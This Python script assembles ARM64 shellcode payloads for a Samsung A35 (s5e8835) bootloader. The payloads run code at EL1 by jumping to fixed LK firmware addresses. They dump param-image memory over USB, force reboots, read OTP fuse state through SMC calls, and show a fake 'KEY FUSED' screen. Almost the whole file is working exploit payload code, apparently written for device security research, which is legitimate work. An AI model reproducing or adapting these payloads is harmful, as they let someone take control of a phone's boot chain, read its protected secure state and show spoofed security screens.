#!/usr/bin/env python3
"""A35 (s5e8835) test payloads, assembled in-process with keystone."""
from keystone import KS_ARCH_ARM64, KS_MODE_LITTLE_ENDIAN, Ks


def asm(source, address=0):
    ks = Ks(KS_ARCH_ARM64, KS_MODE_LITTLE_ENDIAN)
    encoding, _ = ks.asm(source, address)
    return bytes(encoding)


# Writes 0x1337c0de5a5a5a5a to 0xe1000000, requests a reboot through
# reboot_in_bl (0x11863c00, bit 1), then spins.  Same shape as the M35
# payload_magic_reset_m35.S that proved EL1 execution on s5e8835.
MARKER = """
    movz x9, #0x0000
    movk x9, #0xe100, lsl #16
    movz x10, #0x5a5a
    movk x10, #0x5a5a, lsl #16
    movk x10, #0xc0de, lsl #32
    movk x10, #0x1337, lsl #48
    str x10, [x9]
    movz w10, #0x3c00
    movk w10, #0x1186, lsl #16
    ldr w11, [x10]
    orr w11, w11, #2
    str w11, [x10]
spin:
    b spin
"""


# Proves EL1 execution by calling LK's own USB TX (0xf480fe9c) with an
# 8-byte string, then setting a DRAM marker and requesting reboot.
PROOF = """
    movz w10, #0x3341
    movk w10, #0x4535, lsl #16
    movz w11, #0x314c
    movk w11, #0x4b4f, lsl #16
    str w10, [sp]
    str w11, [sp, #4]
    mov x0, sp
    mov w1, #8
    movz x9, #0xfe9c
    movk x9, #0xf480, lsl #16
    blr x9
    movz x9, #0x0000
    movk x9, #0xe100, lsl #16
    movz x10, #0x5a5a
    movk x10, #0x5a5a, lsl #16
    movk x10, #0xc0de, lsl #32
    movk x10, #0x1337, lsl #48
    str x10, [x9]
    movz w10, #0x3c00
    movk w10, #0x1186, lsl #16
    ldr w11, [x10]
    orr w11, w11, #2
    str w11, [x10]
spin:
    b spin
"""


# Reads the first 0x40 bytes of the param image (0xf4c7d6b4) and sends them
# over LK's USB TX, then spins. Read-only: no flash write.
PARAM_DUMP = """
    movz x9, #0x0000
    movk x9, #0xf4c7, lsl #16
    add x9, x9, #0x6b4
    mov x0, x9
    mov w1, #0x40
    movz x9, #0xfe9c
    movk x9, #0xf480, lsl #16
    blr x9
spin:
    b spin
"""


# Reads 8 bytes at 0xf4c7d6b4 (param magic/size) and 8 bytes at 0xf4c7d8c4
# (items 4/5) via byte copies to the aligned stack, sending each over the
# proven 8-byte USB TX, then spins.
PARAM_DUMP8 = """
    movz x9, #0x0000
    movk x9, #0xf4c7, lsl #16
    add x9, x9, #0x6b4
    mov x10, sp
    mov w12, #16
copy1:
    ldrb w11, [x9], #1
    strb w11, [x10], #1
    subs w12, w12, #1
    b.ne copy1
    mov x0, sp
    mov w1, #8
    movz x9, #0xfe9c
    movk x9, #0xf480, lsl #16
    blr x9
    movz x9, #0x0000
    movk x9, #0xf4c7, lsl #16
    add x9, x9, #0x8c4
    add x10, sp, #8
    mov w12, #8
copy2:
    ldrb w11, [x9], #1
    strb w11, [x10], #1
    subs w12, w12, #1
    b.ne copy2
    add x0, sp, #8
    mov w1, #8
    movz x9, #0xfe9c
    movk x9, #0xf480, lsl #16
    blr x9
spin:
    b spin
"""


# Cosmetic fuse-screen demo: prints "KEY FUSED" and animated dots through LK's
# printf (0xf485b4d4) and spins. NO SMC, NO OTP, NO FUSE.
FUSE_DEMO = """
    movz w10, #0x454b
    movk w10, #0x2059, lsl #16
    str w10, [sp]
    movz w10, #0x5546
    movk w10, #0x4553, lsl #16
    str w10, [sp, #4]
    movz w10, #0x0a44
    str w10, [sp, #8]
    mov x0, sp
    mov w1, #0
    movz x9, #0xb4d4
    movk x9, #0xf485, lsl #16
    blr x9
    movz w12, #0x14
    movz w13, #0x2e
particle:
    strb w13, [sp, #0x10]
    strb wzr, [sp, #0x11]
    add x0, sp, #0x10
    mov w1, #0
    movz x9, #0xb4d4
    movk x9, #0xf485, lsl #16
    blr x9
    movz w14, #0x200, lsl #16
delay:
    subs w14, w14, #1
    b.ne delay
    subs w12, w12, #1
    b.ne particle
spin:
    b spin
"""


# Read-only OTP state scan: SMC 0xC2001014 with selectors 0x101, 0x112, 0x113,
# each result reported with an 8-byte USB TX, then spins.
# NO write/use selector is ever issued.
OTP_SCAN = """
    movz x0, #0x1014
    movk x0, #0xc200, lsl #16
    mov w1, #0x101
    mov x2, #0
    mov x3, #0
    smc #0
    str x0, [sp]
    movz x0, #0x1014
    movk x0, #0xc200, lsl #16
    mov w1, #0x112
    mov x2, #0
    mov x3, #0
    smc #0
    str x0, [sp, #8]
    movz x0, #0x1014
    movk x0, #0xc200, lsl #16
    mov w1, #0x113
    mov x2, #0
    mov x3, #0
    smc #0
    str x0, [sp, #0x10]
    mov x0, sp
    mov w1, #8
    movz x9, #0xfe9c
    movk x9, #0xf480, lsl #16
    blr x9
    add x0, sp, #8
    mov w1, #8
    movz x9, #0xfe9c
    movk x9, #0xf480, lsl #16
    blr x9
    add x0, sp, #0x10
    mov w1, #8
    movz x9, #0xfe9c
    movk x9, #0xf480, lsl #16
    blr x9
spin:
    b spin
"""


if __name__ == "__main__":
    for name in ("MARKER", "PROOF", "PARAM_DUMP", "PARAM_DUMP8", "FUSE_DEMO",
                 "OTP_SCAN"):
        code = asm(globals()[name])
        print(f"{name}: {len(code)} bytes")
        print(code.hex())
